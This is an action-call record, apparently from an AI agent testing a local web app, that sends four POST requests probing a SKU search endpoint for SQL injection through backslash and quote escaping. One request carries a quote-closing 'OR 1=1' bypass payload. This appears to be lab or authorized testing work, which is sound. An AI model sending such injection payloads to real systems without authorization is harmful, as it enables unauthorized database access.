# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"bs_single","params":{"form":{"search":"\\"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"单个反斜杠输入，检测引号转义实现","tool_name":"do_http_request"},{"identifier":"bs_wildcard","params":{"form":{"search":"%\\"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"通配符+反斜杠输入，观察是否报 SQL 错误","tool_name":"do_http_request"},{"identifier":"bs_escape_or","params":{"form":{"search":"%\\' OR 1=1-- -"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"反斜杠转义闭合引号绕过尝试","tool_name":"do_http_request"},{"identifier":"bs_two","params":{"form":{"search":"\\\\"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_search.php"},"reason":"双反斜杠对照，区分转义实现","tool_name":"do_http_request"}]}
```

